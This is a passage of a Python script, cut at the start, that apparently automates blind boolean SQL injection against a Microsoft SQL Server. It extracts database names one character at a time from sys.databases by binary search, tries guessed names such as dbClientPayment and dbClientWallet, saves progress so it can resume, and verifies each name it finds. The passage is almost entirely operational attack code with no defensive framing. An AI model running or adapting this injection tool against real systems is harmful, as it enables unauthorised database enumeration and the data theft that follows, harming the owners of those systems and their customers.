                cur.setdefault('part_tested', []).append(c); save_state()
                if r is True:
                    cur['name'] = c
                    cur['verify'] = True
                    save_state()
                    break
            if cur.get('name'):
                continue
            cur['part_done'] = True
            save_state()

        # hint candidates for partial prefix (e.g. prefix 'dbCli' L=15 -> dbClient*)
        if cur['prefix'] and not cur.get('hint_done') and len(cur['prefix']) >= 4:
            hc = []
            for base in ('dbClient', 'dbClients', 'dbClientService', 'dbClientMgr'):
                for s in ('Manager', 'Service', 'Account', 'Payment', 'Profile', 'Config',
                          'Portal', 'Admin', 'Setting', 'Settings', 'Wallet', 'Card'):
                    c = base + s
                    if c.startswith(cur['prefix']) and len(c) == L and c not in cur.get('hint_tested', []):
                        hc.append(c)
            hc = sorted(set(hc))
            for c in hc[:4]:
                r = probe_bool("(SELECT MIN(name) FROM sys.databases WHERE database_id>4 AND name>N'%s')=N'%s'" % (
                    esc(state['prev']), esc(c)), 'db_hint')
                if r is None:
                    cur['err'] = True; save_state(); return
                cur.setdefault('hint_tested', []).append(c); save_state()
                if r is True:
                    cur['name'] = c
                    cur['verify'] = True
                    save_state()
                    break
            cur['hint_done'] = True
            save_state()
            if cur.get('name'):
                continue

        # char-by-char bisect from current prefix (charset-accelerated: 63-symbol alphabet)
        ALPHA = '0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ_abcdefghijklmnopqrstuvwxyz'
        while len(cur['prefix']) < L:
            pos = len(cur['prefix']) + 1
            if cur.get('c_pos') != pos:
                cur['c_pos'] = pos
                if cur.get('cset_mode') == 'ascii':
                    cur['c_lo'] = 32; cur['c_hi'] = 126
                else:
                    cur['c_lo'] = 0; cur['c_hi'] = len(ALPHA) - 1
                save_state()
            if not cur.get('cset_mode'):
                r = probe_bool("(SELECT MIN(name) FROM sys.databases WHERE database_id>4 AND name>N'%s') LIKE N'%%[^0-9A-Za-z_]%%'" % esc(state['prev']), 'db_cset')
                if r is None:
                    cur['err'] = True; save_state(); return
                cur['cset_mode'] = 'ascii' if r else 'alpha'
                if cur['cset_mode'] == 'ascii':
                    cur['c_lo'] = 32; cur['c_hi'] = 126
                else:
                    cur['c_lo'] = 0; cur['c_hi'] = len(ALPHA) - 1
                save_state()
            if cur['cset_mode'] == 'alpha':
                while cur['c_lo'] < cur['c_hi']:
                    mid = (cur['c_lo'] + cur['c_hi']) // 2
                    r = probe_bool("(SELECT ASCII(SUBSTRING(MIN(name),%d,1)) FROM sys.databases WHERE database_id>4 AND name>N'%s')<=%d" % (
                        pos, esc(state['prev']), ord(ALPHA[mid])), 'db_alp')
                    if r is None:
                        cur['err'] = True; save_state(); return
                    if r:
                        cur['c_hi'] = mid
                    else:
                        cur['c_lo'] = mid + 1
                    save_state()
                ch = ALPHA[cur['c_lo']]
            else:
                while cur['c_lo'] < cur['c_hi']:
                    mid = (cur['c_lo'] + cur['c_hi']) // 2
                    r = probe_bool("(SELECT ASCII(SUBSTRING(MIN(name),%d,1)) FROM sys.databases WHERE database_id>4 AND name>N'%s')<=%d" % (
                        pos, esc(state['prev']), mid), 'db_asc')
                    if r is None:
                        cur['err'] = True; save_state(); return
                    if r:
                        cur['c_hi'] = mid
                    else:
                        cur['c_lo'] = mid + 1
                    save_state()
                ch = chr(cur['c_lo'])
            cur['prefix'] = cur['prefix'] + ch
            cur['c_pos'] = 0
            if cur.get('cset_mode') == 'ascii':
                cur['c_lo'] = 32; cur['c_hi'] = 126
            else:
                cur['c_lo'] = 0; cur['c_hi'] = len(ALPHA) - 1
            save_state()

        name = cur['prefix']
        r = probe_bool("(SELECT COUNT(*) FROM sys.databases WHERE name=N'%s')>0" % esc(name), 'db_verify')
        cur['verify'] = r
        save_state()
        print('CUR extracted=%r verify=%s' % (name, r))
        if r is True:
            cur['name'] = name
            save_state()
            continue
        else:
            state['verify_fail'].append({'prev': state['prev'], 'name': name, 'run': RUN_SEQ})
            cur['err'] = True
            save_state()
            return


try:
    run()
except StopRun as e:
    print('STOPRUN %s' % e.reason)
except Exception as e:
    print('EXC %s %r' % (type(e).__name__, e))

# summary
summ = {
    'run_seq': RUN_SEQ,
    'gate': state.get('gate'),
    'kw': state.get('kw'),
    'prev': state.get('prev'),
    'processed': state.get('processed'),
    'checks': state.get('checks'),
    'finished': state.get('finished'),
    'verify_fail': state.get('verify_fail'),
    'err500': len(state.get('err500', [])),
    'n': N,
    't': int(time.time() - T0),
}
print('SUMMARY ' + json.dumps(summ, ensure_ascii=False))
print('STATE_JSON ' + json.dumps({'run_seq': RUN_SEQ, 'n': N, 't': int(time.time() - T0),
                                   'finished': state.get('finished'),
                                   'processed': len(state.get('processed', []))}))
print('DONE')
